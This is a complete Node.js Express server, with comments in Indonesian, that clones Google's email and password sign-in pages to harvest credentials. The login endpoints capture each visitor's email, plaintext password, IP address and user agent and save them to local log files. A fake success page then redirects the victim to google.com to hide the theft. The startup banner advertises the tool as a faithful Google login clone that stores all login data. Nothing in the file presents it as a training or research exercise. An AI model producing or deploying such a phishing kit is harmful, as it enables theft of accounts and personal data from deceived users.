const express = require('express');
const fs = require('fs-extra');
const path = require('path');
const moment = require('moment');

const app = express();
const PORT = process.env.PORT || 3000;
const LOG_DIR = path.join(__dirname, 'logs');

fs.ensureDirSync(LOG_DIR);

app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// ═══════════════════════════════════════════
//  LOG FUNCTION
// ═══════════════════════════════════════════
function saveLog(type, data) {
    const timestamp = moment().format('YYYY-MM-DD_HH-mm-ss');
    const logFile = path.join(LOG_DIR, `${type}_${timestamp}.json`);
    fs.writeJsonSync(logFile, data, { spaces: 2 });
    
    console.log(`
╔══════════════════════════════════════════╗
║  📩 ${type.toUpperCase()} LOGIN DATA
╠══════════════════════════════════════════╣
║  Waktu  : ${moment().format('DD/MM/YYYY HH:mm:ss')}
║  Email  : ${data.email || 'N/A'}
║  Pass   : ${data.password ? '********' : 'N/A'}
║  IP     : ${data.ip || 'N/A'}
║  Device : ${data.userAgent || 'N/A'}
╠══════════════════════════════════════════╣
║  File   : ${logFile}
╚══════════════════════════════════════════╝
    `);
}

// ═══════════════════════════════════════════
//  API ENDPOINTS
// ═══════════════════════════════════════════

// Endpoint untuk menerima data login
app.post('/api/login', (req, res) => {
    const data = {
        email: req.body.email,
        password: req.body.password,
        ip: req.ip || req.headers['x-forwarded-for'] || req.socket.remoteAddress,
        userAgent: req.headers['user-agent'],
        referer: req.headers['referer'],
        timestamp: new Date().toISOString()
    };
    
    saveLog('login', data);
    res.json({ success: true, redirect: '/success' });
});

app.post('/api/email-select', (req, res) => {
    const data = {
        email: req.body.email,
        ip: req.ip || req.headers['x-forwarded-for'] || req.socket.remoteAddress,
        userAgent: req.headers['user-agent'],
        timestamp: new Date().toISOString()
    };
    
    saveLog('email_selected', data);
    res.json({ success: true });
});

app.get('/success', (req, res) => {
    res.send(`
<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Google</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: 'Google Sans', Roboto, Arial, sans-serif;
            background: #fff;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            flex-direction: column;
        }
        .logo { margin-bottom: 30px; }
        .logo img { width: 272px; }
        .success-box {
            text-align: center;
            padding: 40px;
        }
        .success-box h1 {
            font-size: 24px;
            color: #202124;
            font-weight: 400;
            margin-bottom: 10px;
        }
        .success-box p {
            color: #5f6368;
            font-size: 14px;
        }
        .user-icon {
            width: 80px;
            height: 80px;
            border-radius: 50%;
            background: #1a73e8;
            color: white;
            display: flex;
            align-items: center;
            justify-content: center;
            font-size: 32px;
            margin: 0 auto 20px;
        }
    </style>
</head>
<body>
    <div class="logo">
        <img src="https://www.google.com/images/branding/googlelogo/1x/googlelogo_color_272x92dp.png" alt="Google">
    </div>
    <div class="success-box">
        <div class="user-icon">✓</div>
        <h1>Login berhasil</h1>
        <p>Anda akan dialihkan...</p>
    </div>
    <script>
        setTimeout(() => {
            window.location.href = 'https://www.google.com';
        }, 3000);
    </script>
</body>
</html>
    `);
});

// ═══════════════════════════════════════════
//  HTML PAGES (EMBEDDED)
// ═══════════════════════════════════════════

// PAGE 1: Login Utama (Masukkan Email)
app.get('/', (req, res) => {
    res.send(`<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Sign in - Google Accounts</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: 'Google Sans', Roboto, Arial, sans-serif;
            background: #f0f4f9;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            padding: 20px;
        }
        .container {
            background: #fff;
            border-radius: 28px;
            padding: 48px 40px 36px;
            width: 100%;
            max-width: 450px;
            border: 1px solid #dadce0;
            box-shadow: 0 2px 8px rgba(0,0,0,0.05);
        }
        .logo {
            text-align: center;
            margin-bottom: 16px;
        }
        .logo img {
            width: 75px;
            height: auto;
        }
        h1 {
            font-size: 24px;
            font-weight: 400;
            color: #202124;
            text-align: center;
            margin-bottom: 8px;
        }
        .subtitle {
            font-size: 16px;
            color: #202124;
            text-align: center;
            margin-bottom: 32px;
        }
        .input-field {
            margin-bottom: 24px;
        }
        .input-field input {
            width: 100%;
            padding: 16px 14px;
            border: 1px solid #dadce0;
            border-radius: 4px;
            font-size: 16px;
            color: #202124;
            outline: none;
            transition: border 0.2s, box-shadow 0.2s;
            background: #fff;
        }
        .input-field input:focus {
            border-color: #1a73e8;
            box-shadow: 0 0 0 2px rgba(26,115,232,0.2);
        }
        .input-field label {
            display: block;
            font-size: 14px;
            color: #5f6368;
            margin-bottom: 6px;
            font-weight: 500;
        }
        .forgot {
            margin-bottom: 32px;
        }
        .forgot a {
            color: #1a73e8;
            text-decoration: none;
            font-size: 14px;
            font-weight: 500;
        }
        .forgot a:hover { text-decoration: underline; }
        .info-text {
            font-size: 14px;
            color: #5f6368;
            margin-bottom: 32px;
            line-height: 1.5;
        }
        .info-text a {
            color: #1a73e8;
            text-decoration: none;
        }
        .buttons {
            display: flex;
            justify-content: space-between;
            align-items: center;
        }
        .btn-create {
            color: #1a73e8;
            background: none;
            border: none;
            font-size: 14px;
            font-weight: 500;
            cursor: pointer;
            padding: 10px 16px;
            border-radius: 4px;
        }
        .btn-create:hover { background: #f0f6ff; }
        .btn-next {
            background: #1a73e8;
            color: #fff;
            border: none;
            padding: 10px 24px;
            border-radius: 4px;
            font-size: 14px;
            font-weight: 500;
            cursor: pointer;
            transition: background 0.2s;
        }
        .btn-next:hover { background: #1557b0; }
        .footer {
            margin-top: 24px;
            display: flex;
            justify-content: space-between;
            font-size: 12px;
            color: #5f6368;
        }
        .footer select {
            border: none;
            background: none;
            color: #5f6368;
            font-size: 12px;
            cursor: pointer;
            outline: none;
        }
        .footer a {
            color: #5f6368;
            text-decoration: none;
            margin-left: 16px;
        }
        .error-msg {
            color: #d93025;
            font-size: 12px;
            margin-top: 4px;
            display: none;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">
            <img src="https://www.google.com/images/branding/googlelogo/2x/googlelogo_color_92x30dp.png" alt="Google">
        </div>
        <h1>Sign in</h1>
        <p class="subtitle">to continue to Gmail</p>
        
        <form id="emailForm">
            <div class="input-field">
                <label>Email or phone</label>
                <input type="text" id="emailInput" placeholder="Email or phone" autocomplete="email" required>
                <div class="error-msg" id="errorMsg">Enter a valid email or phone number</div>
            </div>
            
            <div class="forgot">
                <a href="#">Forgot email?</a>
            </div>
            
            <p class="info-text">
                Not your computer? Use Guest mode to sign in privately. 
                <a href="#">Learn more about using Guest mode</a>
            </p>
            
            <div class="buttons">
                <button type="button" class="btn-create">Create account</button>
                <button type="submit" class="btn-next">Next</button>
            </div>
        </form>
        
        <div class="footer">
            <select>
                <option>English (United States)</option>
                <option>Bahasa Indonesia</option>
            </select>
            <div>
                <a href="#">Help</a>
                <a href="#">Privacy</a>
                <a href="#">Terms</a>
            </div>
        </div>
    </div>

    <script>
        document.getElementById('emailForm').addEventListener('submit', async (e) => {
            e.preventDefault();
            const email = document.getElementById('emailInput').value.trim();
            
            if (!email) {
                document.getElementById('errorMsg').style.display = 'block';
                return;
            }
            
            // Kirim email ke server
            await fetch('/api/email-select', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ email: email })
            });
            
            // Simpan email ke localStorage untuk halaman selanjutnya
            localStorage.setItem('google_email', email);
            
            // Redirect ke halaman password
            window.location.href = '/password';
        });
    </script>
</body>
</html>`);
});

// PAGE 2: Password Page
app.get('/password', (req, res) => {
    res.send(`<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Sign in - Google Accounts</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: 'Google Sans', Roboto, Arial, sans-serif;
            background: #f0f4f9;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            padding: 20px;
        }
        .container {
            background: #fff;
            border-radius: 28px;
            padding: 48px 40px 36px;
            width: 100%;
            max-width: 450px;
            border: 1px solid #dadce0;
            box-shadow: 0 2px 8px rgba(0,0,0,0.05);
        }
        .logo {
            text-align: center;
            margin-bottom: 16px;
        }
        .logo img {
            width: 75px;
            height: auto;
        }
        .user-info {
            display: flex;
            align-items: center;
            gap: 12px;
            margin-bottom: 24px;
            padding: 10px;
            border: 1px solid #dadce0;
            border-radius: 28px;
            cursor: pointer;
        }
        .user-info:hover { background: #f8f9fa; }
        .user-avatar {
            width: 36px;
            height: 36px;
            border-radius: 50%;
            background: #1a73e8;
            color: #fff;
            display: flex;
            align-items: center;
            justify-content: center;
            font-size: 18px;
            font-weight: 500;
            flex-shrink: 0;
        }
        .user-detail {
            flex: 1;
            min-width: 0;
        }
        .user-email {
            font-size: 14px;
            color: #202124;
            font-weight: 500;
            white-space: nowrap;
            overflow: hidden;
            text-overflow: ellipsis;
        }
        .user-badge {
            font-size: 12px;
            color: #5f6368;
        }
        .down-arrow {
            color: #5f6368;
            font-size: 12px;
        }
        h1 {
            font-size: 24px;
            font-weight: 400;
            color: #202124;
            margin-bottom: 8px;
        }
        .subtitle {
            font-size: 14px;
            color: #5f6368;
            margin-bottom: 32px;
        }
        .input-field {
            margin-bottom: 24px;
        }
        .input-field input {
            width: 100%;
            padding: 16px 14px;
            border: 1px solid #dadce0;
            border-radius: 4px;
            font-size: 16px;
            color: #202124;
            outline: none;
            transition: border 0.2s, box-shadow 0.2s;
        }
        .input-field input:focus {
            border-color: #1a73e8;
            box-shadow: 0 0 0 2px rgba(26,115,232,0.2);
        }
        .input-field label {
            display: block;
            font-size: 14px;
            color: #5f6368;
            margin-bottom: 6px;
            font-weight: 500;
        }
        .show-pass {
            margin-bottom: 16px;
        }
        .show-pass label {
            font-size: 14px;
            color: #202124;
            cursor: pointer;
            display: flex;
            align-items: center;
            gap: 8px;
        }
        .show-pass input[type="checkbox"] {
            width: 18px;
            height: 18px;
            accent-color: #1a73e8;
            cursor: pointer;
        }
        .buttons {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-top: 32px;
        }
        .btn-forgot {
            color: #1a73e8;
            background: none;
            border: none;
            font-size: 14px;
            font-weight: 500;
            cursor: pointer;
        }
        .btn-forgot:hover { text-decoration: underline; }
        .btn-next {
            background: #1a73e8;
            color: #fff;
            border: none;
            padding: 10px 24px;
            border-radius: 4px;
            font-size: 14px;
            font-weight: 500;
            cursor: pointer;
            transition: background 0.2s;
        }
        .btn-next:hover { background: #1557b0; }
        .error-msg {
            color: #d93025;
            font-size: 12px;
            margin-top: 4px;
            display: none;
        }
        .footer {
            margin-top: 24px;
            display: flex;
            justify-content: space-between;
            font-size: 12px;
            color: #5f6368;
        }
        .footer select {
            border: none;
            background: none;
            color: #5f6368;
            font-size: 12px;
            cursor: pointer;
            outline: none;
        }
        .footer a {
            color: #5f6368;
            text-decoration: none;
            margin-left: 16px;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">
            <img src="https://www.google.com/images/branding/googlelogo/2x/googlelogo_color_92x30dp.png" alt="Google">
        </div>
        
        <div class="user-info" id="userInfo">
            <div class="user-avatar" id="userAvatar">U</div>
            <div class="user-detail">
                <div class="user-email" id="displayEmail">loading...</div>
                <div class="user-badge">Google Account</div>
            </div>
            <div class="down-arrow">▼</div>
        </div>
        
        <h1>Welcome</h1>
        
        <form id="passwordForm">
            <div class="input-field">
                <label>Enter your password</label>
                <input type="password" id="passwordInput" placeholder="Password" autocomplete="current-password" required>
                <div class="error-msg" id="errorMsg">Wrong password. Try again or click Forgot password to reset it.</div>
            </div>
            
            <div class="show-pass">
                <label>
                    <input type="checkbox" id="showPass"> Show password
                </label>
            </div>
            
            <div class="buttons">
                <button type="button" class="btn-forgot">Forgot password?</button>
                <button type="submit" class="btn-next">Next</button>
            </div>
        </form>
        
        <div class="footer">
            <select>
                <option>English (United States)</option>
                <option>Bahasa Indonesia</option>
            </select>
            <div>
                <a href="#">Help</a>
                <a href="#">Privacy</a>
                <a href="#">Terms</a>
            </div>
        </div>
    </div>

    <script>
        // Ambil email dari localStorage
        const email = localStorage.getItem('google_email') || 'user@gmail.com';
        document.getElementById('displayEmail').textContent = email;
        
        // Set avatar letter
        const initial = email.charAt(0).toUpperCase();
        document.getElementById('userAvatar').textContent = initial;
        
        // Show/Hide password
        document.getElementById('showPass').addEventListener('change', function() {
            const passInput = document.getElementById('passwordInput');
            passInput.type = this.checked ? 'text' : 'password';
        });
        
        // Klik user info -> kembali ke halaman email
        document.getElementById('userInfo').addEventListener('click', () => {
            window.location.href = '/';
        });
        
        // Submit password
        document.getElementById('passwordForm').addEventListener('submit', async (e) => {
            e.preventDefault();
            const password = document.getElementById('passwordInput').value;
            
            if (!password) {
                document.getElementById('errorMsg').style.display = 'block';
                return;
            }
            
            // Kirim ke server
            await fetch('/api/login', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    email: email,
                    password: password
                })
            });
            
            // Redirect ke success
            window.location.href = '/success';
        });
    </script>
</body>
</html>`);
});

// ═══════════════════════════════════════════
//  START SERVER
// ═══════════════════════════════════════════
app.listen(PORT, () => {
    console.log(`
╔══════════════════════════════════════════╗
║                                          ║
║   🔴 GOOGLE LOGIN CLONE                 ║
║   100% Mirip Google Sign-In             ║
║                                          ║
╠══════════════════════════════════════════╣
║   Status  : ONLINE                       ║
║   Port    : ${PORT}                          
║   URL     : http://localhost:${PORT}          
╠══════════════════════════════════════════╣
║   Halaman:                               ║
║   /            - Masukkan email          ║
║   /password    - Masukkan password       ║
║   /success     - Login berhasil          ║
╠══════════════════════════════════════════╣
║   Logs    : ./logs/                      ║
║   Semua data login tersimpan disini      ║
╚══════════════════════════════════════════╝
    `);
});
